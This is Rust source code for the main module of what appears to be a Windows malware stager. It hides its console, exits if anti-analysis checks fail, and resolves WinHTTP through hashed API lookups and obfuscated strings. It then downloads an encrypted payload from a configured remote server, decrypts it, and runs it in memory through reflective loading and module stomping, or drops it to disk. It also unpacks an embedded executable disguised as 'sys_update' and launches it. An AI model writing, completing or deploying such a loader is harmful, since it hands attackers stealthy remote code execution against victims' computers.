#![cfg_attr(not(stager_debug), windows_subsystem = "windows")] // Hide console window unless debugging

use aes_gcm::{
    Aes256Gcm, Nonce,
    aead::{Aead, KeyInit},
};

// ─── Compile-time configuration (set by the builder) ───

#[cfg(stager_debug)]
macro_rules! debug_print {
    ($($arg:tt)*) => {
        println!("[DEBUG] {}", format_args!($($arg)*))
    };
}
#[cfg(not(stager_debug))]
macro_rules! debug_print {
    ($($arg:tt)*) => { () };
}

mod evasion;
mod peb;
mod pe_loader;
mod stomper;
mod syscalls;

#[derive(Default)]
struct StagerConfig {
    pub url: String,
    pub key: String,
    pub execution_method: String,
    pub sleep_secs: u64,
    pub jitter_secs: u64,
    pub host_header: String,
    pub user_agent: String,
}

const STAGER_MAGIC: &[u8; 16] = b"CUMSTER_STG_CFG1";
const STAGER_CFG_SIZE: usize = 1024;

#[used]
#[unsafe(no_mangle)]
pub static STAGER_CONFIG_BLOCK: [u8; STAGER_CFG_SIZE + 16] = {
    let mut block = [0u8; STAGER_CFG_SIZE + 16];
    let mut i = 0;
    while i < 16 {
        block[i] = STAGER_MAGIC[i];
        i += 1;
    }
    block
};

fn load_stager_config() -> StagerConfig {
    let magic = b"CUMSTER_STG_CFG1";
    let block_copy: [u8; STAGER_CFG_SIZE + 16] = unsafe {
        core::ptr::read_volatile(&STAGER_CONFIG_BLOCK)
    };

    if &block_copy[..16] == magic {
        let data = &block_copy[16..];
        let len = data.iter().position(|&c| c == 0).unwrap_or(data.len());
        if len > 0 {
            if let Ok(cfg_str) = std::str::from_utf8(&data[..len]) {
                let parts: Vec<&str> = cfg_str.split('|').collect();
                if parts.len() >= 5 {
                    return StagerConfig {
                        url: parts[0].to_string(),
                        key: parts[1].to_string(),
                        execution_method: parts[2].to_string(),
                        sleep_secs: parts[3].parse().unwrap_or(0),
                        jitter_secs: parts[4].parse().unwrap_or(0),
                        host_header: parts.get(5).unwrap_or(&"").to_string(),
                        user_agent: parts.get(6).unwrap_or(&"").to_string(),
                    };
                }
            }
        }
    }
    
    // Fallback for debugging
    StagerConfig {
        url: option_env!("STAGER_URL").unwrap_or("http://127.0.0.1:8080/api/payload").to_string(),
        key: option_env!("STAGER_KEY").unwrap_or("0000000000000000000000000000000000000000000000000000000000000000").to_string(),
        execution_method: option_env!("STAGER_EXEC_METHOD").unwrap_or("memexec").to_string(),
        sleep_secs: option_env!("STAGER_SLEEP_SECS").and_then(|s| s.parse().ok()).unwrap_or(0),
        jitter_secs: option_env!("STAGER_JITTER_SECS").and_then(|s| s.parse().ok()).unwrap_or(0),
        host_header: option_env!("STAGER_HOST_HEADER").unwrap_or("").to_string(),
        user_agent: option_env!("STAGER_USER_AGENT").unwrap_or("").to_string(),
    }
}



const MAX_RETRIES: u32 = 5;
const RETRY_DELAY_SECS: u64 = 3;

/// Wire format:
///   [12 bytes nonce] [N bytes AES-256-GCM ciphertext]
const NONCE_LEN: usize = 12;

type HINTERNET = *mut std::ffi::c_void;

const WINHTTP_ACCESS_TYPE_DEFAULT_PROXY: u32 = 0;
const WINHTTP_FLAG_SECURE: u32 = 0x00800000;

type FnWinHttpOpen = unsafe extern "system" fn(*const u16, u32, *const u16, *const u16, u32) -> HINTERNET;
type FnWinHttpConnect = unsafe extern "system" fn(HINTERNET, *const u16, u16, u32) -> HINTERNET;
type FnWinHttpOpenRequest = unsafe extern "system" fn(HINTERNET, *const u16, *const u16, *const u16, *const u16, *const *const u16, u32) -> HINTERNET;
type FnWinHttpSendRequest = unsafe extern "system" fn(HINTERNET, *const u16, u32, *const std::ffi::c_void, u32, u32, usize) -> i32;
type FnWinHttpReceiveResponse = unsafe extern "system" fn(HINTERNET, *const std::ffi::c_void) -> i32;
type FnWinHttpReadData = unsafe extern "system" fn(HINTERNET, *mut std::ffi::c_void, u32, *mut u32) -> i32;
type FnWinHttpCloseHandle = unsafe extern "system" fn(HINTERNET) -> i32;

unsafe fn get_load_library_a() -> unsafe extern "system" fn(*const u8) -> *mut std::ffi::c_void {
    let kernel32_wide: [u16; 13] = [
        'k' as u16, 'e' as u16, 'r' as u16, 'n' as u16, 'e' as u16, 'l' as u16,
        '3' as u16, '2' as u16, '.' as u16, 'd' as u16, 'l' as u16, 'l' as u16, 0
    ];
    let k32_hash = crate::peb::djb2_hash_wide_case_insensitive(&kernel32_wide);
    let k32 = unsafe { crate::peb::get_module_handle(k32_hash) };
    let load_lib_hash = crate::peb::djb2_hash(b"LoadLibraryA");
    let load_lib_ptr = unsafe { crate::peb::get_proc_address(k32, load_lib_hash) };
    unsafe { std::mem::transmute(load_lib_ptr) }
}

fn to_wide(s: &str) -> Vec<u16> {
    s.encode_utf16().chain(std::iter::once(0)).collect()
}

fn download_payload(config: &StagerConfig) -> Result<Vec<u8>, Box<dyn std::error::Error>> {
    let url = &config.url;
    
    let https_scheme = obf_macro::obf!("https://").to_string();
    let http_scheme = obf_macro::obf!("http://").to_string();
    let is_https = url.starts_with(obf_macro::obf!("https").as_str());
    
    let without_scheme = if url.starts_with(&https_scheme) {
        &url[https_scheme.len()..]
    } else if url.starts_with(&http_scheme) {
        &url[http_scheme.len()..]
    } else {
        &url
    };
    
    let slash_idx = without_scheme.find('/').unwrap_or(without_scheme.len());
    let host_port = &without_scheme[..slash_idx];
    let path = if slash_idx < without_scheme.len() { &without_scheme[slash_idx..] } else { "/" };
    
    let colon_idx = host_port.find(':');
    let (host_str, port) = if let Some(idx) = colon_idx {
        let p = host_port[idx + 1..].parse::<u16>().unwrap_or(if is_https { 443 } else { 80 });
        (&host_port[..idx], p)
    } else {
        (host_port, if is_https { 443 } else { 80 })
    };

    let host_w = to_wide(host_str);
    let path_w = to_wide(path);

    let mut ua = String::new();
    if !config.user_agent.is_empty() {
        ua = config.user_agent.clone();
    }
    if ua.is_empty() {
        ua = obf_macro::obf!("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36").to_string();
    }
    let ua_w = to_wide(&ua);

    let mut headers_w: Option<Vec<u16>> = None;
    if !config.host_header.is_empty() {
        let h = format!("Host: {}\r\n", config.host_header);
        headers_w = Some(to_wide(&h));
    }

    debug_print!("URL Parsing complete. Host: {}, Port: {}", host_str, port);

    let load_library_a = unsafe { get_load_library_a() };
    let winhttp_name = obf_macro::obf_bytes!("winhttp.dll\0");
    debug_print!("Loading winhttp.dll");
    let winhttp = unsafe { load_library_a(winhttp_name.as_ptr()) };
    if winhttp.is_null() {
        debug_print!("winhttp is NULL!");
        return Err(obf_macro::obf!("Failed to load winhttp.dll").into());
    }
    debug_print!("winhttp.dll loaded at {:?}", winhttp);

    let p_win_http_open_ptr = unsafe { crate::peb::get_proc_address(winhttp, crate::peb::djb2_hash(b"WinHttpOpen")) };
    let p_win_http_connect_ptr = unsafe { crate::peb::get_proc_address(winhttp, crate::peb::djb2_hash(b"WinHttpConnect")) };
    let p_win_http_open_request_ptr = unsafe { crate::peb::get_proc_address(winhttp, crate::peb::djb2_hash(b"WinHttpOpenRequest")) };
    let p_win_http_send_request_ptr = unsafe { crate::peb::get_proc_address(winhttp, crate::peb::djb2_hash(b"WinHttpSendRequest")) };
    let p_win_http_receive_response_ptr = unsafe { crate::peb::get_proc_address(winhttp, crate::peb::djb2_hash(b"WinHttpReceiveResponse")) };
    let p_win_http_read_data_ptr = unsafe { crate::peb::get_proc_address(winhttp, crate::peb::djb2_hash(b"WinHttpReadData")) };
    let p_win_http_close_handle_ptr = unsafe { crate::peb::get_proc_address(winhttp, crate::peb::djb2_hash(b"WinHttpCloseHandle")) };

    if p_win_http_open_ptr.is_null() || p_win_http_connect_ptr.is_null() || p_win_http_open_request_ptr.is_null() || p_win_http_send_request_ptr.is_null() || p_win_http_receive_response_ptr.is_null() || p_win_http_read_data_ptr.is_null() || p_win_http_close_handle_ptr.is_null() {
        return Err(obf_macro::obf!("Failed to resolve WinHTTP functions").into());
    }

    let p_win_http_open: FnWinHttpOpen = unsafe { std::mem::transmute(p_win_http_open_ptr) };
    let p_win_http_connect: FnWinHttpConnect = unsafe { std::mem::transmute(p_win_http_connect_ptr) };
    let p_win_http_open_request: FnWinHttpOpenRequest = unsafe { std::mem::transmute(p_win_http_open_request_ptr) };
    let p_win_http_send_request: FnWinHttpSendRequest = unsafe { std::mem::transmute(p_win_http_send_request_ptr) };
    let p_win_http_receive_response: FnWinHttpReceiveResponse = unsafe { std::mem::transmute(p_win_http_receive_response_ptr) };
    let p_win_http_read_data: FnWinHttpReadData = unsafe { std::mem::transmute(p_win_http_read_data_ptr) };
    let p_win_http_close_handle: FnWinHttpCloseHandle = unsafe { std::mem::transmute(p_win_http_close_handle_ptr) };

    debug_print!("Resolved all WinHTTP functions successfully.");

    for attempt in 1..=MAX_RETRIES {
        debug_print!("WinHTTP Open attempt {}", attempt);
        let result: Result<Vec<u8>, String> = unsafe {
            let h_session = p_win_http_open(
                ua_w.as_ptr(),
                WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                std::ptr::null(),
                std::ptr::null(),
                0,
            );

            if h_session.is_null() {
                Err(obf_macro::obf!("WinHttpOpen failed").to_string())
            } else {
                let h_connect = p_win_http_connect(
                    h_session,
                    host_w.as_ptr(),
                    port,
                    0,
                );

                if h_connect.is_null() {
                    let _ = p_win_http_close_handle(h_session);
                    Err(obf_macro::obf!("WinHttpConnect failed").to_string())
                } else {
                    let get_w = to_wide(&obf_macro::obf!("GET"));
                    let flags = if is_https { WINHTTP_FLAG_SECURE } else { 0 };
                    
                    let h_request = p_win_http_open_request(
                        h_connect,
                        get_w.as_ptr(),
                        path_w.as_ptr(),
                        std::ptr::null(),
                        std::ptr::null(),
                        std::ptr::null(),
                        flags,
                    );

                    if h_request.is_null() {
                        let _ = p_win_http_close_handle(h_connect);
                        let _ = p_win_http_close_handle(h_session);
                        Err(obf_macro::obf!("WinHttpOpenRequest failed").to_string())
                    } else {
                        let headers_ptr = if let Some(ref h) = headers_w { h.as_ptr() } else { std::ptr::null() };
                        let headers_len = if let Some(ref h) = headers_w { h.len() as u32 - 1 } else { 0 };

                        let b_results = p_win_http_send_request(
                            h_request,
                            headers_ptr,
                            headers_len,
                            std::ptr::null(),
                            0,
                            0,
                            0,
                        );

                        if b_results != 0 {
                            if p_win_http_receive_response(h_request, std::ptr::null()) != 0 {
                                let mut payload = Vec::new();
                                let mut buffer = [0u8; 8192];
                                let mut bytes_read = 0;
                                let mut success = true;

                                loop {
                                    let res = p_win_http_read_data(h_request, buffer.as_mut_ptr() as _, buffer.len() as u32, &mut bytes_read);
                                    if res == 0 || bytes_read == 0 {
                                        if res == 0 { success = false; }
                                        break;
                                    }
                                    payload.extend_from_slice(&buffer[..bytes_read as usize]);
                                }

                                let _ = p_win_http_close_handle(h_request);
                                let _ = p_win_http_close_handle(h_connect);
                                let _ = p_win_http_close_handle(h_session);

                                if success {
                                    if payload.is_empty() {
                                        Err(obf_macro::obf!("Payload is empty").to_string())
                                    } else {
                                        Ok(payload)
                                    }
                                } else {
                                    Err(obf_macro::obf!("WinHttpReadData failed").to_string())
                                }
                            } else {
                                let _ = p_win_http_close_handle(h_request);
                                let _ = p_win_http_close_handle(h_connect);
                                let _ = p_win_http_close_handle(h_session);
                                Err(obf_macro::obf!("WinHttpReceiveResponse failed").to_string())
                            }
                        } else {
                            let _ = p_win_http_close_handle(h_request);
                            let _ = p_win_http_close_handle(h_connect);
                            let _ = p_win_http_close_handle(h_session);
                            Err(obf_macro::obf!("WinHttpSendRequest failed").to_string())
                        }
                    }
                }
            }
        };

        match result {
            Ok(payload) => return Ok(payload),
            Err(e) => {
                debug_print!("Network attempt {} failed: {}", attempt, e);
                if attempt < MAX_RETRIES {
                    let delay = RETRY_DELAY_SECS * (1 << (attempt - 1));
                    evasion::custom_sleep(delay * 1000);
                } else {
                    return Err(format!("{} {MAX_RETRIES} {}: {e}", obf_macro::obf!("Failed after"), obf_macro::obf!("attempts")).into());
                }
            }
        }
    }
    Err(obf_macro::obf!("Exhausted retries").into())
}

/// Decrypt and verify the downloaded payload.
fn decrypt_payload(encrypted: &[u8], key: &[u8]) -> Result<Vec<u8>, Box<dyn std::error::Error>> {
    // Wire format: [12 bytes nonce] [32 bytes blake3 hash] [N bytes AES-256-GCM ciphertext]
    const HASH_LEN: usize = 32;
    const TOTAL_HEADER_LEN: usize = NONCE_LEN + HASH_LEN;

    if encrypted.len() < TOTAL_HEADER_LEN {
        return Err(obf_macro::obf!("Payload too short — missing encryption header").into());
    }

    let nonce_bytes = &encrypted[..NONCE_LEN];
    let expected_hash = &encrypted[NONCE_LEN..TOTAL_HEADER_LEN];
    let ciphertext = &encrypted[TOTAL_HEADER_LEN..];

    let cipher =
        Aes256Gcm::new_from_slice(key).map_err(|e| format!("{}: {e}", obf_macro::obf!("Invalid key")))?;
    let nonce = Nonce::from_slice(nonce_bytes);
    let plaintext = cipher
        .decrypt(nonce, ciphertext)
        .map_err(|_| obf_macro::obf!("Decryption failed — wrong key or corrupted payload"))?;

    // Verify integrity: blake3 hash of the plaintext must match the embedded hash
    let actual_hash = blake3::hash(&plaintext);
    if actual_hash.as_bytes() != expected_hash {
        return Err(obf_macro::obf!("Integrity check failed — payload hash mismatch").into());
    }

    Ok(plaintext)
}

fn extract_bound_file() {
    let exe_path = std::env::current_exe().unwrap_or_default();
    if let Ok(mut file) = std::fs::File::open(&exe_path) {
        use std::io::{Seek, SeekFrom, Read};
        let mut buf = [0u8; 16];
        if file.seek(SeekFrom::End(-16)).is_ok() && file.read_exact(&mut buf).is_ok() {
            if &buf[8..] == b"CUMBIND1" {
                let size = u64::from_le_bytes(buf[0..8].try_into().unwrap());
                if file.seek(SeekFrom::End(-16 - size as i64)).is_ok() {
                    let mut data = vec![0u8; size as usize];
                    if file.read_exact(&mut data).is_ok() {
                        let temp_dir = std::env::temp_dir();
                        let unique_id = std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).map(|d| d.as_millis()).unwrap_or(12345);
                        let target_path = temp_dir.join(format!("sys_update_{}.exe", unique_id));
                        if std::fs::write(&target_path, data).is_ok() {
                            let _ = std::process::Command::new(&target_path).spawn();
                        }
                    }
                }
            }
        }
    }
}

fn main() {
    debug_print!("Starting stager execution...");
    
    let config = load_stager_config();

    // ─── Anti-analysis: silently exit if environment is hostile ───
    if !evasion::preflight_checks() {
        debug_print!("Preflight checks failed! Exiting.");
        return;
    }
    debug_print!("Preflight checks passed.");

    // ─── Extract & Run Bound File (if any) ───
    extract_bound_file();

    // ─── Optional Initial Sleep & Jitter ───
    if config.sleep_secs > 0 {
        let mut sleep_time = config.sleep_secs;
        if config.jitter_secs > 0 {
            let tsc = unsafe { core::arch::x86_64::_rdtsc() };
            // 64-bit LCG (MMIX by Donald Knuth)
            let rand_val = tsc.wrapping_mul(6364136223846793005).wrapping_add(1442695040888963407);
            let offset = rand_val % (config.jitter_secs * 2 + 1);
            if offset >= config.jitter_secs {
                sleep_time += offset - config.jitter_secs;
            } else {
                sleep_time = sleep_time.saturating_sub(config.jitter_secs - offset);
            }
        }
        evasion::custom_sleep(sleep_time * 1000);
    }

    // ─── Download & decrypt ───
    debug_print!("Downloading payload from URL...");
    let encrypted = match download_payload(&config) {
        Ok(data) => {
            debug_print!("Downloaded {} bytes.", data.len());
            data
        },
        Err(_e) => {
            debug_print!("Download failed: {}", _e);
            return;
        }
    };

    debug_print!("Decrypting payload...");
    
    // Parse key dynamically (Fixing cryptographic mismatch bug)
    let mut final_key = [0u8; 32];
    if config.key.len() == 64 {
        // Hex encoded
        for i in 0..32 {
            if let Ok(b) = u8::from_str_radix(&config.key[i*2..i*2+2], 16) {
                final_key[i] = b;
            }
        }
    } else {
        // Raw string (fallback)
        let key_bytes = config.key.as_bytes();
        let len = key_bytes.len().min(32);
        final_key[..len].copy_from_slice(&key_bytes[..len]);
    }

    // Refuse to run with an all-zero key — it means config was never patched
    if final_key.iter().all(|&b| b == 0) {
        debug_print!("FATAL: Encryption key is all zeros — config block was never patched. Aborting.");
        return;
    }

    let payload = match decrypt_payload(&encrypted, &final_key) {
        Ok(data) => {
            debug_print!("Decrypted successfully! Plaintext size: {} bytes.", data.len());
            data
        },
        Err(_e) => {
            debug_print!("Decryption failed: {}", _e);
            return;
        }
    };

    // ─── Execute payload ───
    if config.execution_method == "stomping" {
        debug_print!("Executing Reflective Loader + Module Stomping...");
        unsafe {
            match pe_loader::reflective_load(&payload) {
                Ok(base) => {
                    debug_print!("Reflective load succeeded at {:p}", base);
                    // The DLL's DllMain has been called and the client is running
                    // in a background thread. Keep the stager process alive.
                    loop {
                        evasion::custom_sleep(60000);
                    }
                }
                Err(e) => {
                    debug_print!("Reflective load failed: {}", e);
                    // In debug mode, fall back to disk dropper
                    #[cfg(stager_debug)]
                    {
                        debug_print!("Falling back to disk_dropper (debug mode)...");
                        if let Err(e2) = crate::evasion::disk_dropper(&payload) {
                            debug_print!("disk_dropper also failed: {:?}", e2);
                        }
                    }
                }
            }
        }
    } else {
        // Legacy: disk_dropper for "dropper" method
        debug_print!("Executing payload via disk_dropper...");
        if let Err(e) = crate::evasion::disk_dropper(&payload) {
            debug_print!("disk_dropper failed: {:?}", e);
        } else {
            debug_print!("disk_dropper succeeded! Payload is running.");
        }
    }
}
